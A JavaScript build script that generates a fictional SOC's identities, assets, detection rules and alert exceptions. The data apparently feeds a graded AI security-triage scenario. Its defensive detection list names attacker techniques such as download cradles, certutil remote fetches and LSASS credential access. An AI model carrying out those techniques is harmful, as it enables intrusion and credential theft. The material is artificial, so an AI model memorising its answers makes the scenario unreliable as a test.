// Builds data/ for the security triage guide: Caldmoor Logistics, a made-up
// European freight group, whose SOC runs an AI triage agent. Everything
// private (hosts, people, alerts, runs) is invented from a seed, and the
// documents people wrote are in scripts/corpus. The public layer (CISA KEV,
// MITRE ATT&CK, CVE IDs, NSA's web shell guidance, NIST SP 800-61r3) is real
// and read from downloads, never fetched here.
//
//   node scripts/build.mjs --raw /tmp/guides-raw/security-triage
//
// `--raw` holds kev/known_exploited_vulnerabilities.csv,
// attack/enterprise-attack.json, attack/LICENSE.txt, public/nsa/README.md and
// public/nist/NIST.SP.800-61r3.pdf (data/SOURCES.md says where each came
// from). The CVE pool, cut down from an NVD fetch, is kept in
// scripts/corpus/nvd-cves.json as [{cve, keyword, band, published}]. Every
// value comes from one seeded generator, so a run writes the same files, but
// for the one PDF's creation date. The scenario date is 2 November 2026.
//
// The tables are what the systems hold, and they are out of date as such
// systems are. Nothing here decides the answer: scripts/verify.mjs works it
// out from data/.

import { createHash } from "node:crypto";
import { copyFileSync, mkdirSync, readFileSync, rmSync } from "node:fs";
import { join } from "node:path";
import process from "node:process";
import {
  addDays,
  htmlToPdf,
  iso,
  parseCsv,
  random,
  sqlInserts,
  toCsv,
  write,
} from "../../../_shared/lib.mjs";

const ROOT = join(import.meta.dirname, "..");
const DATA = join(ROOT, "data");
const rawAt = process.argv.indexOf("--raw");
const RAW =
  rawAt > 0 ? process.argv[rawAt + 1] : "/tmp/guides-raw/security-triage";

const r = random(20261102);
const SCENARIO = "2026-11-02";
// The scenario's now: the hero alert has just fired.
const NOW = `${SCENARIO}T06:41:12Z`;
const pad = (n, w) => String(n).padStart(w, "0");
const assert = (cond, message) => {
  if (!cond) throw new Error(`build: ${message}`);
};
const stamp = (date, h, m, s = 0) =>
  `${date}T${pad(h, 2)}:${pad(m, 2)}:${pad(s, 2)}Z`;
const plusSeconds = (at, seconds) =>
  new Date(new Date(at).getTime() + seconds * 1000)
    .toISOString()
    .replace(".000Z", "Z");
const between = (from, to) =>
  addDays(from, r.int(0, Math.round((new Date(to) - new Date(from)) / 864e5)));
const money = (n) => Math.round(n * 10000) / 10000;

// ---------------------------------------------------------------- Public data

// KEV as CISA publishes it, without its `notes` column: third-party links, which
// its licence says are bound by those sites' own terms.
const kevRows = parseCsv(
  readFileSync(join(RAW, "kev/known_exploited_vulnerabilities.csv"), "utf8"),
);
const KEV = new Map(kevRows.map((k) => [k.cveID, k]));
const kevColumns = [
  "cveID",
  "vendorProject",
  "product",
  "vulnerabilityName",
  "dateAdded",
  "shortDescription",
  "requiredAction",
  "dueDate",
  "knownRansomwareCampaignUse",
  "forensicTriage",
  "cwes",
];

// ATT&CK Enterprise as one row per technique, from its STIX bundle.
const stix = JSON.parse(
  readFileSync(join(RAW, "attack/enterprise-attack.json"), "utf8"),
).objects;
const attackId = (o) =>
  o.external_references?.find((e) => e.source_name === "mitre-attack")
    ?.external_id;
const patterns = stix.filter((o) => o.type === "attack-pattern");
const byStix = new Map(patterns.map((o) => [o.id, o]));
const revokedBy = new Map(
  stix
    .filter(
      (o) =>
        o.type === "relationship" &&
        o.relationship_type === "revoked-by" &&
        byStix.has(o.source_ref) &&
        byStix.has(o.target_ref),
    )
    .map((o) => [
      attackId(byStix.get(o.source_ref)),
      attackId(byStix.get(o.target_ref)),
    ]),
);
const firstSentence = (text) => {
  const clean = (text || "")
    .replace(/\(Citation:[^)]*\)/g, "")
    .replace(/\[([^\]]+)\]\([^)]*\)/g, "$1")
    .replace(/<[^>]+>/g, "")
    .replace(/\s+/g, " ")
    .trim();
  const m = /^.*?[.!?](?=\s+[A-Z]|$)/.exec(clean);
  return (m ? m[0] : clean).slice(0, 300);
};
const attackRows = patterns
  .map((o) => {
    const id = attackId(o);
    return {
      technique_id: id,
      name: o.name,
      tactics: (o.kill_chain_phases || []).map((k) => k.phase_name).join(";"),
      platforms: (o.x_mitre_platforms || []).join(";"),
      is_subtechnique: !!o.x_mitre_is_subtechnique,
      parent_technique_id: o.x_mitre_is_subtechnique ? id.split(".")[0] : "",
      revoked: !!o.revoked,
      revoked_by_id: revokedBy.get(id) || "",
      deprecated: !!o.x_mitre_deprecated,
      version: o.x_mitre_version || "",
      modified: (o.modified || "").slice(0, 10),
      url:
        o.external_references?.find((e) => e.source_name === "mitre-attack")
          ?.url || "",
      summary: firstSentence(o.description),
    };
  })
  .sort((a, b) => a.technique_id.localeCompare(b.technique_id));
const ATTACK = new Map(attackRows.map((t) => [t.technique_id, t]));
assert(
  ATTACK.get("T1100")?.revoked_by_id === "T1505.003",
  "T1100 isn't revoked by T1505.003",
);

// Real CVE IDs per product, for findings that aren't on KEV. Only the ID, a
// severity band of its published score and its publication date (so no host
// has it before it was published) are used, and only those are kept.
const nvd = JSON.parse(
  readFileSync(join(import.meta.dirname, "corpus", "nvd-cves.json"), "utf8"),
);
const CVE_POOL = {};
const CVE_BAND = new Map();
for (const c of nvd) {
  if (KEV.has(c.cve)) continue;
  (CVE_POOL[c.keyword] ||= []).push({ cve: c.cve, published: c.published });
  CVE_BAND.set(c.cve, c.band);
}
for (const list of Object.values(CVE_POOL))
  list.sort((a, b) => (a.cve < b.cve ? -1 : 1));

// ---------------------------------------------------------------- People

const TEAM = {
  ingrid: {
    id: "ID-10011",
    name: "Ingrid Solheim",
    title: "Head of Security Operations",
    dept: "Security Operations",
  },
  naledi: {
    id: "ID-10012",
    name: "Naledi Mokoena",
    title: "Incident Response Lead",
    dept: "Security Operations",
  },
  farah: {
    id: "ID-10013",
    name: "Farah Haddad",
    title: "Senior SOC Analyst",
    dept: "Security Operations",
  },
  mateus: {
    id: "ID-10014",
    name: "Mateus Oliveira",
    title: "SOC Analyst",
    dept: "Security Operations",
  },
  callum: {
    id: "ID-10015",
    name: "Callum Reid",
    title: "SOC Analyst",
    dept: "Security Operations",
  },
  priya: {
    id: "ID-10016",
    name: "Priya Venkataraman",
    title: "SOC Analyst",
    dept: "Security Operations",
  },
  yuki: {
    id: "ID-10017",
    name: "Yuki Tanabe",
    title: "Detection Engineer",
    dept: "Security Operations",
  },
  emeka: {
    id: "ID-10018",
    name: "Emeka Obi",
    title: "Security Automation Engineer",
    dept: "Security Operations",
  },
  tomasz: {
    id: "ID-10021",
    name: "Tomasz Wrona",
    title: "Partner Portal Platform Owner",
    dept: "Customer Platforms",
  },
  aisling: {
    id: "ID-10022",
    name: "Aisling Byrne",
    title: "Collaboration Services Manager",
    dept: "IT Services",
  },
  deepak: {
    id: "ID-10023",
    name: "Deepak Rao",
    title: "Build Platform Lead",
    dept: "Engineering Productivity",
  },
  lucia: {
    id: "ID-10024",
    name: "Lucia Ferreira",
    title: "Integration Services Lead",
    dept: "Customer Platforms",
  },
  anneke: {
    id: "ID-10025",
    name: "Anneke de Vries",
    title: "Tracking Platform Owner",
    dept: "Customer Platforms",
  },
  oskar: {
    id: "ID-10026",
    name: "Oskar Lindqvist",
    title: "API Platform Owner",
    dept: "Customer Platforms",
  },
  hana: {
    id: "ID-10027",
    name: "Hana Novak",
    title: "Infrastructure Manager",
    dept: "IT Services",
  },
  rafael: {
    id: "ID-10028",
    name: "Rafael Quintero",
    title: "Chief Information Security Officer",
    dept: "Security",
  },
  paula: {
    id: "ID-10031",
    name: "Paula Renner",
    title: "Payroll Officer",
    dept: "Finance",
  },
  joris: {
    id: "ID-10032",
    name: "Joris Hendriks",
    title: "Site Reliability Engineer",
    dept: "Customer Platforms",
  },
  marit: {
    id: "ID-10033",
    name: "Marit Dahl",
    title: "Network Engineer",
    dept: "IT Services",
  },
  sanjay: {
    id: "ID-10034",
    name: "Sanjay Bhatt",
    title: "Internal Audit Manager",
    dept: "Finance",
  },
  tobias: {
    id: "ID-10035",
    name: "Tobias Brandt",
    title: "Systems Administrator",
    dept: "IT Services",
  },
  noor: {
    id: "ID-10036",
    name: "Noor Rahman",
    title: "Account Manager",
    dept: "Commercial",
  },
  greta: {
    id: "ID-10037",
    name: "Greta Olsen",
    title: "Data Protection Officer",
    dept: "Legal",
  },
};
const FIRST =
  "Adaeze Ahmed Aino Alba Aleksander Amara Amir Anika Antonio Arjun Astrid Beatriz Bilal Bronwen Camille Carlos Chen Chiara Dalia Daniel Dario Dmitri Eilidh Elif Elena Emil Erik Esra Fatima Felix Fiona Gabriel Giulia Goran Greta Hamza Hannah Hector Helena Ibrahim Ilse Imani Ines Ioana Isaac Ivana Jakub Jana Javier Jonas Julia Kamal Karina Katarzyna Kofi Lars Leila Lena Liam Lina Lukas Magda Marek Maria Marta Milan Mina Nadia Nikos Nora Olga Omar Paolo Pavel Petra Rania Rosa Ruben Samir Sara Sean Selin Sofia Stefan Tariq Teresa Theo Tunde Ulla Valentina Vera Viktor Wiebke Yara Yusuf Zofia".split(
    " ",
  );
const LAST =
  "Abara Adeyemi Andersen Arslan Bakker Balan Becker Bianchi Blom Bogdan Brandt Campbell Carvalho Castro Celik Cohen Costa Dahl Dimitrov Dubois Eriksson Fischer Fontaine Gallagher Garcia Gruber Hansen Horvat Hughes Iyer Jansen Jensen Kaya Kelly Kowalski Kozak Larsen Laurent Lewandowski Lopez Maes Mahmoud Marin Meyer Moreau Murphy Nagy Nielsen Nowak Okafor Olsen Ortiz Papadakis Peeters Petrov Popescu Rahman Rossi Ruiz Santos Schmidt Sharma Silva Simonsen Smit Sorensen Stanev Szabo Tan Toth Tran Ueda Vasquez Visser Wagner Walsh Weber Wojcik Yilmaz Zhang Zielinski".split(
    " ",
  );
const DEPTS = {
  "Freight Operations": [
    "Operations Controller",
    "Planner",
    "Depot Supervisor",
    "Customs Agent",
    "Claims Handler",
  ],
  Finance: [
    "Accounts Payable Clerk",
    "Financial Analyst",
    "Payroll Officer",
    "Treasury Analyst",
  ],
  "Customer Platforms": [
    "Software Engineer",
    "Site Reliability Engineer",
    "Product Manager",
  ],
  "Engineering Productivity": ["Build Engineer", "Software Engineer"],
  "IT Services": [
    "Systems Administrator",
    "Service Desk Analyst",
    "Network Engineer",
    "Database Administrator",
  ],
  "Human Resources": ["HR Partner", "Recruiter"],
  Commercial: ["Account Manager", "Sales Executive", "Pricing Analyst"],
};
const slug = (s) =>
  s
    .normalize("NFD")
    .replace(/[̀-ͯ]/g, "")
    .toLowerCase()
    .replace(/[^a-z]+/g, ".")
    .replace(/^\.|\.$/g, "");

const identities = [];
for (const p of Object.values(TEAM))
  identities.push({
    identity_id: p.id,
    upn: `${slug(p.name)}@caldmoor.example`,
    display_name: p.name,
    kind: "human",
    department: p.dept,
    title: p.title,
    manager_id:
      p.id === TEAM.rafael.id
        ? ""
        : p.dept === "Security Operations" && p.id !== TEAM.ingrid.id
          ? TEAM.ingrid.id
          : TEAM.rafael.id,
    status: "active",
    privileged:
      p.dept === "Security Operations" || /Owner|Manager|Lead/.test(p.title),
    mfa_enrolled: true,
    created_on: between("2019-02-01", "2024-06-30"),
    last_sign_in_at: stamp(
      addDays(SCENARIO, -r.int(0, 2)),
      r.int(6, 18),
      r.int(0, 59),
    ),
  });
const seenNames = new Set(identities.map((i) => i.upn));
let nextHuman = 10100;
while (identities.length < 1180) {
  const first = r.pick(FIRST),
    last = r.pick(LAST),
    upn = `${slug(first)}.${slug(last)}@caldmoor.example`;
  if (seenNames.has(upn)) continue;
  seenNames.add(upn);
  const dept = r.weighted({
    "Freight Operations": 52,
    Finance: 9,
    "Customer Platforms": 9,
    "Engineering Productivity": 4,
    "IT Services": 8,
    "Human Resources": 4,
    Commercial: 14,
  });
  const status = r.weighted({ active: 94, leaver: 5, suspended: 1 });
  identities.push({
    identity_id: `ID-${nextHuman++}`,
    upn,
    // HR's older feed wrote some names last name first, in capitals.
    display_name: r.bool(0.03)
      ? `${last.toUpperCase()}, ${first}`
      : `${first} ${last}`,
    kind: "human",
    department: dept,
    title: r.pick(DEPTS[dept]),
    manager_id: "",
    status,
    privileged: dept === "IT Services" && r.bool(0.4),
    mfa_enrolled: status === "active" ? r.bool(0.97) : r.bool(0.8),
    created_on: between("2015-03-01", "2026-09-30"),
    last_sign_in_at:
      status === "active"
        ? stamp(addDays(SCENARIO, -r.int(0, 20)), r.int(5, 19), r.int(0, 59))
        : "",
  });
}
const humans = identities.slice(Object.keys(TEAM).length);
for (const h of humans) h.manager_id = r.pick(humans.slice(0, 60)).identity_id;
humans.slice(0, 60).forEach((h) => (h.manager_id = TEAM.hana.id));
const serviceNames = [
  "svc-tomcat-portal",
  "svc-confluence",
  "svc-activemq",
  "svc-tracking",
  "svc-api-gateway",
  "svc-jenkins",
  "svc-backup",
  "svc-sccm",
  "svc-vuln-scan",
  "svc-monitoring",
  "svc-edi-sftp",
  "svc-payroll-batch",
  "svc-bi-etl",
  "svc-ansible",
  "svc-triage-agent",
];
for (let i = 0; identities.length < 1300; i++) {
  const name =
    i < serviceNames.length ? serviceNames[i] : `svc-app-${pad(i, 3)}`;
  identities.push({
    identity_id: `ID-${20000 + i}`,
    upn: `${name}@caldmoor.example`,
    display_name: name,
    kind: "service",
    department: "IT Services",
    title: "Service account",
    manager_id: "",
    status: "active",
    privileged: /backup|sccm|ansible|vuln-scan/.test(name),
    mfa_enrolled: false,
    created_on: between("2017-01-01", "2025-12-31"),
    last_sign_in_at: stamp(
      addDays(SCENARIO, -r.int(0, 3)),
      r.int(0, 23),
      r.int(0, 59),
    ),
  });
}
// Nobody has signed in after the scenario's now. A sign-in drawn later that
// morning folds back into the whole minutes before it, from 05:00 for people
// (the earliest they sign in) and midnight for services, so the day keeps its
// sign-ins: (minutes since the start) modulo (whole minutes from the start to
// now). No draw.
for (const i of identities) {
  if (i.last_sign_in_at <= NOW) continue;
  assert(i.last_sign_in_at.startsWith(SCENARIO), `${i.upn} signs in after`);
  const start = `${SCENARIO}T${i.kind === "service" ? "00" : "05"}:00:00Z`;
  const minutes = (at) => Math.floor((new Date(at) - new Date(start)) / 6e4);
  i.last_sign_in_at = plusSeconds(
    start,
    (minutes(i.last_sign_in_at) % minutes(NOW)) * 60,
  );
}
const svc = (name) =>
  identities.find((i) => i.display_name === name).identity_id;
const activeHumans = humans.filter((h) => h.status === "active");

// ---------------------------------------------------------------- Assets

const assets = [];
let nextAsset = 40001;
function addAsset(a) {
  const row = {
    asset_id: `AST-${nextAsset++}`,
    hostname: a.hostname,
    fqdn: `${a.hostname.toLowerCase()}.corp.caldmoor.example`,
    asset_class: a.asset_class,
    criticality: a.criticality,
    environment: a.environment ?? "production",
    internet_facing:
      a.asset_class === "internet_facing_app" ||
      /^(edge-gw|vpn-gw|fw-edge)-/.test(a.hostname),
    os: a.os,
    business_service: a.business_service,
    owner_identity_id: a.owner,
    fronted_by: a.fronted_by ?? "",
    location: a.location ?? r.pick(["LHR", "RTM", "GDN", "MAD"]),
    patch_group: a.patch_group ?? r.pick(["PG-A", "PG-B", "PG-C", "PG-D"]),
    edr_agent_version: `7.${r.int(14, 19)}.${r.int(0, 9)}`,
    first_seen: a.first_seen ?? between("2021-01-01", "2025-11-30"),
    last_seen: addDays(SCENARIO, -r.int(0, 1)),
    decommissioned_on: "",
  };
  assets.push(row);
  return row;
}
const fleet = (prefix, n, common, width = 2) =>
  Array.from({ length: n }, (_, i) =>
    addAsset({ hostname: `${prefix}-${pad(i + 1, width)}`, ...common(i) }),
  );
const LINUX = "Red Hat Enterprise Linux 8.10",
  UBUNTU = "Ubuntu 22.04 LTS",
  WINSRV = "Windows Server 2022";

const wiki = fleet("wiki-prd", 3, () => ({
  asset_class: "internet_facing_app",
  criticality: "tier-1",
  os: LINUX,
  business_service: "Partner Knowledge Base (Confluence Data Center)",
  owner: TEAM.aisling.id,
  fronted_by: "edge-gw-01",
  location: "LHR",
  patch_group: "PG-WEB-1",
}));
const portal = fleet("portal-prd", 4, (i) => ({
  asset_class: "internet_facing_app",
  criticality: "tier-1",
  os: LINUX,
  business_service: "Partner Portal (Apache Tomcat)",
  owner: TEAM.tomasz.id,
  fronted_by: i < 2 ? "edge-gw-02" : "edge-gw-01",
  location: "RTM",
  patch_group: "PG-WEB-2",
}));
const edi = fleet("edi-prd", 2, () => ({
  asset_class: "internet_facing_app",
  criticality: "tier-1",
  os: LINUX,
  business_service: "EDI Gateway (Apache ActiveMQ)",
  owner: TEAM.lucia.id,
  fronted_by: "edge-gw-01",
  location: "RTM",
  patch_group: "PG-WEB-2",
}));
const track = fleet("track-prd", 6, () => ({
  asset_class: "internet_facing_app",
  criticality: "tier-2",
  os: UBUNTU,
  business_service: "Shipment Tracking",
  owner: TEAM.anneke.id,
  fronted_by: "edge-gw-01",
  location: "RTM",
  patch_group: "PG-WEB-1",
}));
const api = fleet("api-prd", 8, () => ({
  asset_class: "internet_facing_app",
  criticality: "tier-1",
  os: UBUNTU,
  business_service: "Customer API",
  owner: TEAM.oskar.id,
  fronted_by: "edge-gw-01",
  location: "LHR",
  patch_group: "PG-WEB-1",
}));
const ciAgents = fleet(
  "ci-agt",
  60,
  () => ({
    asset_class: "ci_runner",
    criticality: "tier-3",
    os: UBUNTU,
    business_service: "Build and Release",
    owner: TEAM.deepak.id,
    location: "GDN",
    patch_group: "PG-CI",
  }),
  3,
);
const ciControllers = fleet("ci-ctl", 2, () => ({
  asset_class: "internal_app",
  criticality: "tier-2",
  os: UBUNTU,
  business_service: "Build and Release",
  owner: TEAM.deepak.id,
  location: "GDN",
}));
const INTERNAL_APPS = [
  ["erp-app", 6, "ERP"],
  ["erp-mq", 2, "ERP messaging (Apache ActiveMQ)"],
  ["hr-app", 3, "HR Suite"],
  ["fin-app", 4, "Finance Reporting"],
  ["bi-app", 4, "Business Intelligence"],
  ["tms-app", 8, "Transport Management"],
  ["wms-app", 10, "Warehouse Management"],
  ["intranet", 3, "Intranet (Apache Tomcat)"],
  ["itsm-app", 2, "Service Management"],
];
const internal = INTERNAL_APPS.flatMap(([prefix, n, service]) =>
  fleet(prefix, n, () => ({
    asset_class: "internal_app",
    criticality: r.pick(["tier-2", "tier-2", "tier-3"]),
    os: r.pick([LINUX, UBUNTU, WINSRV]),
    business_service: service,
    owner: r.pick(
      humans.filter(
        (h) => h.department === "IT Services" && h.status === "active",
      ),
    ).identity_id,
  })),
);
const stagingApps = fleet("portal-stg", 2, () => ({
  asset_class: "internal_app",
  criticality: "tier-3",
  environment: "staging",
  os: LINUX,
  business_service: "Partner Portal (Apache Tomcat)",
  owner: TEAM.tomasz.id,
  location: "RTM",
}));
const dcs = [
  "dc-lhr-01",
  "dc-lhr-02",
  "dc-rtm-01",
  "dc-rtm-02",
  "dc-gdn-01",
  "dc-mad-01",
].map((hostname) =>
  addAsset({
    hostname,
    asset_class: "domain_controller",
    criticality: "tier-1",
    os: WINSRV,
    business_service: "Active Directory",
    owner: TEAM.hana.id,
    location: hostname.slice(3, 6).toUpperCase(),
  }),
);
const dbServers = fleet("sql", 18, (i) => ({
  asset_class: "db_server",
  criticality: i < 6 ? "tier-1" : "tier-2",
  os: i % 3 ? LINUX : WINSRV,
  business_service: r.pick([
    "ERP",
    "Transport Management",
    "Finance Reporting",
    "Customer API",
  ]),
  owner: TEAM.hana.id,
}));
const fileServers = fleet("fs-ops", 8, () => ({
  asset_class: "file_server",
  criticality: "tier-2",
  os: WINSRV,
  business_service: "Departmental Shares",
  owner: TEAM.hana.id,
}));
const jumpHosts = fleet("jmp-prd", 4, () => ({
  asset_class: "jump_host",
  criticality: "tier-1",
  os: WINSRV,
  business_service: "Privileged Access",
  owner: TEAM.hana.id,
}));
const scanners = fleet("vscan", 3, () => ({
  asset_class: "security_tooling",
  criticality: "tier-2",
  os: UBUNTU,
  business_service: "Vulnerability Scanning",
  owner: TEAM.yuki.id,
  location: "LHR",
}));
const appliances = [
  "edge-gw-01",
  "edge-gw-02",
  "vpn-gw-01",
  "vpn-gw-02",
  "fw-edge-01",
  "fw-edge-02",
  "fw-core-01",
  "fw-core-02",
  "lb-web-01",
  "lb-web-02",
].map((hostname) =>
  addAsset({
    hostname,
    asset_class: "network_appliance",
    criticality: "tier-1",
    os: "Vendor appliance",
    business_service: "Network",
    owner: TEAM.hana.id,
    first_seen: hostname === "edge-gw-02" ? "2026-10-12" : undefined,
  }),
);
// Laptop names are unique: a drawn number already taken moves to the next free one.
// LT-58210 and LT-73044 are named laptops, added below.
const laptopNames = new Set(["LT-58210", "LT-73044"]);
const laptopName = (n) => {
  while (laptopNames.has(`LT-${n}`)) n = n === 99999 ? 10000 : n + 1;
  laptopNames.add(`LT-${n}`);
  return `LT-${n}`;
};
const workstations = Array.from({ length: 640 }, () =>
  addAsset({
    hostname: laptopName(r.int(10000, 99999)),
    asset_class: "workstation",
    criticality: "tier-3",
    os: r.pick(["Windows 11 23H2", "Windows 11 24H2", "macOS 15"]),
    business_service: "End User Computing",
    owner: r.pick(activeHumans).identity_id,
    patch_group: "PG-EUC",
  }),
);
const assetByHost = new Map(assets.map((a) => [a.hostname, a]));

// ---------------------------------------------------------------- Detections

const DETECTIONS = [
  // id, name, severity, source, primary technique, others, created, retired, alerts a month
  [
    "DET-0071",
    "PowerShell download cradle",
    "high",
    "edr",
    "T1086",
    "T1105",
    "2022-05-12",
    "",
    6,
  ],
  [
    "DET-0090",
    "Password spray against VPN",
    "high",
    "idp",
    "T1110.003",
    "",
    "2022-09-01",
    "",
    9,
  ],
  [
    "DET-0101",
    "Impossible travel sign-in",
    "medium",
    "idp",
    "T1078.004",
    "",
    "2023-01-20",
    "",
    22,
  ],
  [
    "DET-0117",
    "Tomcat child process anomaly",
    "high",
    "edr",
    "T1100",
    "",
    "2021-06-15",
    "2026-05-31",
    0,
  ],
  [
    "DET-0122",
    "Malicious attachment opened",
    "high",
    "edr",
    "T1193",
    "T1204.002",
    "2021-08-30",
    "",
    7,
  ],
  [
    "DET-0133",
    "Inbox rule forwarding externally",
    "high",
    "email",
    "T1114.003",
    "",
    "2023-03-02",
    "",
    8,
  ],
  [
    "DET-0140",
    "User-reported phishing email",
    "low",
    "email",
    "T1566.002",
    "",
    "2022-11-11",
    "",
    34,
  ],
  [
    "DET-0152",
    "LSASS memory access",
    "critical",
    "edr",
    "T1003.001",
    "",
    "2022-02-14",
    "",
    7,
  ],
  [
    "DET-0166",
    "RC4 Kerberos service tickets in volume",
    "high",
    "siem",
    "T1558.003",
    "",
    "2023-06-19",
    "",
    5,
  ],
  [
    "DET-0188",
    "Service installed remotely",
    "high",
    "edr",
    "T1569.002",
    "T1021.002",
    "2022-07-05",
    "",
    11,
  ],
  [
    "DET-0201",
    "RDP from a workstation to a server",
    "medium",
    "siem",
    "T1021.001",
    "",
    "2022-10-03",
    "",
    18,
  ],
  [
    "DET-0215",
    "Scheduled task created by a script host",
    "medium",
    "edr",
    "T1053.005",
    "",
    "2023-02-27",
    "",
    12,
  ],
  [
    "DET-0227",
    "Rundll32 making a network connection",
    "medium",
    "edr",
    "T1218.011",
    "",
    "2023-04-17",
    "",
    9,
  ],
  [
    "DET-0239",
    "Archive utility run on a file server",
    "medium",
    "edr",
    "T1560.001",
    "",
    "2023-09-08",
    "",
    8,
  ],
  [
    "DET-0244",
    "Large upload to cloud storage",
    "medium",
    "ndr",
    "T1567.002",
    "",
    "2024-01-22",
    "",
    16,
  ],
  [
    "DET-0256",
    "Privileged group changed",
    "high",
    "siem",
    "T1098",
    "",
    "2022-03-21",
    "",
    7,
  ],
  [
    "DET-0263",
    "Group Policy changed outside a change window",
    "high",
    "siem",
    "T1484.001",
    "",
    "2023-05-15",
    "",
    3,
  ],
  [
    "DET-0277",
    "Beacon-like outbound HTTPS",
    "medium",
    "ndr",
    "T1071.001",
    "",
    "2023-11-06",
    "",
    24,
  ],
  [
    "DET-0283",
    "Certutil fetching a remote file",
    "high",
    "edr",
    "T1105",
    "",
    "2022-12-12",
    "",
    5,
  ],
  [
    "DET-0298",
    "Encoded PowerShell command line",
    "medium",
    "edr",
    "T1059.001",
    "T1027.010",
    "2021-11-29",
    "",
    31,
  ],
  [
    "DET-0305",
    "Local account created outside IAM",
    "medium",
    "edr",
    "T1136.001",
    "",
    "2023-07-24",
    "",
    6,
  ],
  [
    "DET-0318",
    "Port scan from an internal host",
    "low",
    "ndr",
    "T1046",
    "",
    "2022-06-06",
    "",
    21,
  ],
  [
    "DET-0324",
    "Directory enumeration by a non-admin",
    "medium",
    "siem",
    "T1087.002",
    "",
    "2024-02-12",
    "",
    10,
  ],
  [
    "DET-0412",
    "Web server process spawned a command shell",
    "high",
    "edr",
    "T1505.003",
    "T1059.004",
    "2026-06-01",
    "",
    0,
  ],
  [
    "DET-0447",
    "CI job fetched a script from an unknown host",
    "medium",
    "edr",
    "T1105",
    "",
    "2025-03-10",
    "",
    8,
  ],
  [
    "DET-0463",
    "New OAuth application with mail scopes",
    "high",
    "idp",
    "T1098",
    "",
    "2025-07-14",
    "",
    4,
  ],
];
const detections = DETECTIONS.map(
  ([
    detection_id,
    name,
    severity,
    data_source,
    primary_technique_id,
    other_technique_ids,
    created_on,
    retired_on,
  ]) => {
    assert(
      ATTACK.has(primary_technique_id),
      `no technique ${primary_technique_id}`,
    );
    return {
      detection_id,
      name,
      severity,
      data_source,
      primary_technique_id,
      other_technique_ids,
      status: retired_on ? "retired" : "enabled",
      created_on,
      retired_on,
      owner_identity_id: TEAM.yuki.id,
      // Worked out from the alerts below. The draw stays so later draws don't move.
      fp_rate_90d: retired_on ? "" : (r.next(), 0),
    };
  },
);
const detectionById = new Map(detections.map((d) => [d.detection_id, d]));

// ---------------------------------------------------------------- Exceptions

const exceptions = [
  {
    exception_id: "EXC-0018",
    detection_id: "DET-0117",
    asset_class: "ci_runner",
    reason:
      "Integration test suites on build agents start Tomcat and run shell fixtures. Retired with the rule.",
    ticket: "SEC-2231",
    approved_by: TEAM.yuki.id,
    approved_on: "2024-08-19",
    expires_on: "2026-05-31",
    status: "expired",
  },
  {
    exception_id: "EXC-0031",
    detection_id: "DET-0412",
    asset_class: "ci_runner",
    reason:
      "Integration test suites on build agents start Tomcat and run shell fixtures. Carried over from EXC-0018 when DET-0412 replaced the old rule.",
    ticket: "SEC-3390",
    approved_by: TEAM.yuki.id,
    approved_on: "2026-05-28",
    expires_on: "2027-05-31",
    status: "live",
  },
  {
    exception_id: "EXC-0021",
    detection_id: "DET-0117",
    asset_class: "internet_facing_app",
    reason:
      "Carrier rate job: ops re-run carrier-sync on the Partner Portal when a carrier resends a file. Retired with the rule.",
    ticket: "SEC-2604",
    approved_by: TEAM.yuki.id,
    approved_on: "2025-02-18",
    expires_on: "2026-05-31",
    status: "expired",
  },
  {
    exception_id: "EXC-0047",
    detection_id: "DET-0412",
    asset_class: "internet_facing_app",
    reason:
      "Carrier rate job: ops re-run carrier-sync on the Partner Portal when a carrier resends a file. Carried over from EXC-0021 when DET-0412 replaced the old rule.",
    ticket: "SEC-3391",
    approved_by: TEAM.yuki.id,
    approved_on: "2026-05-28",
    expires_on: "2027-05-31",
    status: "live",
  },
  {
    exception_id: "EXC-0044",
    detection_id: "DET-0412",
    asset_class: "internal_app",
    reason:
      "Intranet migration: the old report runner shelled out from Tomcat until cutover.",
    ticket: "SEC-3512",
    approved_by: TEAM.yuki.id,
    approved_on: "2026-06-22",
    expires_on: "2026-08-31",
    status: "expired",
  },
];
const EXCEPTION_SEEDS = [
  [
    "DET-0298",
    "ci_runner",
    "Build scripts encode PowerShell arguments as a matter of course.",
  ],
  [
    "DET-0298",
    "security_tooling",
    "Credentialed scans run encoded PowerShell checks.",
  ],
  ["DET-0318", "security_tooling", "The vulnerability scanners scan."],
  [
    "DET-0188",
    "security_tooling",
    "Credentialed scans install a short-lived service.",
  ],
  [
    "DET-0188",
    "jump_host",
    "Patch orchestration installs its agent from the jump hosts.",
  ],
  [
    "DET-0201",
    "jump_host",
    "Administrators connect through the jump hosts by design.",
  ],
  [
    "DET-0152",
    "security_tooling",
    "EDR's own memory scanner opens LSASS on the scanners.",
  ],
  ["DET-0239", "file_server", "Nightly departmental archive job."],
  ["DET-0244", "db_server", "Encrypted backups to cloud storage."],
  [
    "DET-0277",
    "workstation",
    "The endpoint update client polls on a fixed interval.",
  ],
  [
    "DET-0215",
    "workstation",
    "Software distribution creates scheduled tasks during rollouts.",
  ],
  ["DET-0447", "ci_runner", "Approved mirror for the base image scripts."],
  [
    "DET-0324",
    "security_tooling",
    "Directory checks by the access review tool.",
  ],
  [
    "DET-0101",
    "workstation",
    "Travelling sales staff on the company VPN egress.",
  ],
  ["DET-0227", "workstation", "Printer driver helper."],
  ["DET-0071", "ci_runner", "Bootstrap scripts for Windows build images."],
  ["DET-0283", "internal_app", "Certificate renewal task on the old intranet."],
  ["DET-0305", "workstation", "Vendor support accounts on kiosk builds."],
  ["DET-0256", "jump_host", "Just-in-time admin group membership."],
  [
    "DET-0090",
    "network_appliance",
    "Quarterly password audit by Internal Audit.",
  ],
];
EXCEPTION_SEEDS.forEach(([detection_id, asset_class, reason], i) => {
  const approved = between("2023-02-01", "2026-08-30"),
    expires = addDays(approved, r.int(180, 720));
  exceptions.push({
    exception_id: `EXC-${pad(i < 12 ? 50 + i : 3 + i - 12, 4)}`,
    detection_id,
    asset_class,
    reason,
    ticket: `SEC-${r.int(1800, 3900)}`,
    approved_by: r.pick([TEAM.yuki.id, TEAM.farah.id]),
    approved_on: approved,
    expires_on: expires,
    status: expires < SCENARIO ? "expired" : "live",
  });
});
// Those the documents talk about, as they say.
const pinException = (id, approved_on, expires_on) => {
  const e = exceptions.find((x) => x.exception_id === id);
  assert(e, `no exception ${id}`);
  Object.assign(e, {
    approved_on,
    expires_on,
    status: expires_on < SCENARIO ? "expired" : "live",
  });
};
pinException("EXC-0052", "2024-03-12", "2026-04-15");
pinException("EXC-0057", "2026-01-20", "2027-01-20");
pinException("EXC-0004", "2025-02-05", "2026-04-25");
pinException("EXC-0007", "2024-06-03", "2025-09-24");
